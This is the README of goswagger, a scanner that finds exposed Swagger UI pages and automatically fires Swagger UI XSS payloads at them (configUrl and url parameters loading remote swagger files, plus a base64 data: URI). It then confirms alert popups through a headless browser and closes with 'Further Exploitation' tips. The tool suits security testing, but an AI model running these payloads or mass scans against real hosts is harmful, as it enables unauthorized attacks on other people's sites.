## goswagger

A fast and efficient tool to detect Swagger UI endpoints on web servers. This tool automates the process of testing URLs with wordlist paths to find exposed Swagger UI documentation, which can reveal API endpoints, parameters, and potentially sensitive information.

## Features

- 🔍 **Automatic Swagger UI Detection**: Tests URLs with wordlist paths to find Swagger UI endpoints
- 📋 **Smart Wordlist Management**: Automatically downloads wordlist from GitHub on first run to `~/.config/goswagger/wordlists.txt`
- 🚀 **Concurrent Scanning**: Process multiple URLs in parallel for faster results
- 🎨 **Colored Output**: Color-coded results (Red for FOUND, Green for NOT FOUND)
- 🔄 **Smart Protocol Detection**: Automatically tries HTTPS first, falls back to HTTP if needed
- 🔀 **Redirect Handling**: Follows 1 redirect and checks for Swagger UI indicators in final response
- ✅ **Multi-Indicator Detection**: Checks for multiple Swagger UI indicators in response body
- 🎯 **Domain Tracking**: Skips remaining wordlist entries after first match for a domain
- ⚡ **XSS Payload Testing**: Automatically tests found Swagger UI endpoints with XSS payloads
- 🛡️ **pyxss Validation**: Automatically validates XSS alert popups with [pyxss](https://github.com/rix4uni/pyxss) (headless Chrome) — no extra flags needed
- ⚙️ **Configurable**: Customizable timeout, concurrency, wordlist path, and output options
- 🎯 **Simple Input**: Just pipe URLs from stdin - no complex setup required
- ♻️ **Crash-Safe Resume**: Default-on resume with `resume.cfg`; use `--no-resume` to start fresh

## Prerequisites

* **pyxss**: Required for validating XSS alert popups
https://github.com/rix4uni/pyxss

## Installation

### Install via Go
```yaml
go install github.com/rix4uni/goswagger@latest
```

### Download Prebuilt Binaries
```yaml
wget https://github.com/rix4uni/goswagger/releases/download/v0.0.4/goswagger-linux-amd64-0.0.4.tgz
tar -xvzf goswagger-linux-amd64-0.0.4.tgz
rm -rf goswagger-linux-amd64-0.0.4.tgz
mv goswagger ~/go/bin/goswagger
```

Or download the [latest release](https://github.com/rix4uni/goswagger/releases) for your platform.

### Compile from Source
```yaml
git clone --depth 1 https://github.com/rix4uni/goswagger.git
cd goswagger; go install
```

## Command-Line Flags

| Flag | Description | Default |
|------|-------------|---------|
| `--timeout` | HTTP request timeout in seconds | `30` |
| `--concurrent` | Number of concurrent URL scans | `50` |
| `--wordlist` | Path to wordlist file | `~/.config/goswagger/wordlists.txt` |
| `--verbose` | Show verbose output (wordlist download messages) | `false` |
| `--silent` | Silent mode (suppress banner) | `false` |
| `--version` | Print version and exit | `false` |
| `--nc` | Disable colored output | `false` |
| `--vuln` | Only print `VULNERABLE:` lines from pyxss validation (hide `NOT VULNERABLE`) | `false` |
| `--no-resume` | Disable resume; start fresh and ignore any existing `resume.cfg` | `false` |

## Usage Examples

```yaml
# Test a single URL
echo "example.com" | goswagger

# Test a single URL with protocol
echo "https://example.com" | goswagger

# Test multiple subdomains from a file
cat subs.txt | goswagger

# Test with subfinder output
echo "example.com" | subfinder -duc -silent | goswagger

# Use custom wordlist
cat subs.txt | goswagger --wordlist /path/to/custom/wordlist.txt

# Show verbose output (wordlist download messages)
cat subs.txt | goswagger --verbose

# Combine flags
cat subs.txt | goswagger --concurrent 100 --timeout 60

# Start fresh without resuming
cat subs.txt | goswagger --no-resume

# Found endpoints are automatically validated with pyxss --silent --headless
echo "http://100.42.179.72:9050/" | goswagger --silent

# Only show confirmed vulnerabilities (hide NOT VULNERABLE lines)
cat subs.txt | goswagger --vuln
```

## Swagger UI Detection

The tool checks for the following indicators in the response body:
- `"Swagger UI"`
- `"SwaggerUIBundle"`
- `'swagger-ui.css">'`
- `'id="swagger-ui"'`

The tool accepts HTTP status codes 2xx and 3xx and follows 1 redirect before checking for Swagger UI indicators.

## XSS Payload Testing

The tool automatically tests found Swagger UI endpoints with the following XSS payloads:
- `?configUrl=https://raw.githubusercontent.com/rix4uni/swagger-xss/main/swagger.json`
- `?url=https://raw.githubusercontent.com/rix4uni/swagger-xss/main/swagger.yaml`
- `?configUrl=data:text/html;base64,ewoidXJsIjoiaHR0cHM6Ly9leHViZXJhbnQtaWNlLnN1cmdlLnNoL3Rlc3QueWFtbCIKfQ==`

**Note**: Only URLs with XSS payloads are shown in the output (base FOUND URLs without payloads are suppressed).

## pyxss XSS Validation

After finding Swagger UI endpoints, goswagger automatically pipes the payload URLs to `pyxss --silent --headless` to validate whether an XSS alert actually pops up in a real (headless) browser.

- [pyxss](https://github.com/rix4uni/pyxss) must be installed and in your `PATH` (it uses Chrome/Chromium).
- Output is the pyxss verdict per URL:
  - `VULNERABLE: <url> [Alert text: <alert>]`
  - `NOT VULNERABLE: <url> [No alert found]`
- The `--nc` flag is forwarded to pyxss as `--no-color`.
- Use `--vuln` to print only `VULNERABLE:` lines, hiding `NOT VULNERABLE` output.
- If `pyxss` is not found, goswagger falls back to printing the payload URLs as `FOUND:` lines so you can run the validation manually.

## Wordlist Management

The tool automatically manages the wordlist:
- Default location: `~/.config/goswagger/wordlists.txt`
- On first run, if the wordlist doesn't exist, it automatically:
  1. Creates the `~/.config/goswagger/` directory
  2. Downloads the wordlist from GitHub
- Wordlist source: [rix4uni/WordList](https://github.com/rix4uni/WordList)
- Use `--verbose` flag to see download messages
- Use `--wordlist` flag to specify a custom wordlist path

## Resume Functionality

Resume is enabled by default when scanning from stdin. Progress is saved after each host to a `resume.cfg` file in the current directory in statistics format:

```
scanned=300000
```

If a scan is interrupted (e.g., CTRL+C, terminal closed, system restart), re-run the same command in the same directory to automatically resume. The scanner skips the first `scanned` items and continues.

- To start fresh, use `--no-resume`.
- On successful completion, `resume.cfg` is deleted automatically.

## Interrupt Handling

The scanner responds immediately to the first CTRL+C:

- Pending tasks are cancelled gracefully
- Resume statistics are saved before exiting
- A helpful message is printed indicating how to resume

To resume an interrupted scan, simply run the same command again in the same directory. The scanner will continue from where it left off. The resume file is automatically deleted after successful completion.

## Output

### Default Mode (with pyxss installed)
```yaml
NOT VULNERABLE: http://100.42.179.72:9050/swagger/ui/index?configUrl=https://raw.githubusercontent.com/rix4uni/swagger-xss/main/swagger.json [No alert found]
VULNERABLE: http://api.example.com/swagger-ui/index.html?url=https://raw.githubusercontent.com/rix4uni/swagger-xss/main/swagger.yaml [Alert text: 1]
```

### Fallback Mode (pyxss not installed)
```yaml
FOUND: https://api.example.com/swagger-ui/index.html?configUrl=https://raw.githubusercontent.com/rix4uni/swagger-xss/main/swagger.json
FOUND: https://api.example.com/swagger-ui/index.html?url=https://raw.githubusercontent.com/rix4uni/swagger-xss/main/swagger.yaml
```

**Note**: The tool only prints validated/payload URLs. URLs that don't contain Swagger UI are silently skipped.

## Domain Tracking

The tool implements smart domain tracking:
- When a Swagger UI endpoint is found for a domain, it marks that domain as matched
- All remaining wordlist entries for that domain are skipped
- This significantly improves performance by avoiding unnecessary requests

## Further Exploitation

Once you find a Swagger UI endpoint, you can:
- Browse the API documentation
- Test API endpoints directly
- Look for sensitive information in API schemas
- Test for XSS vulnerabilities using the XSS payload URLs in the output

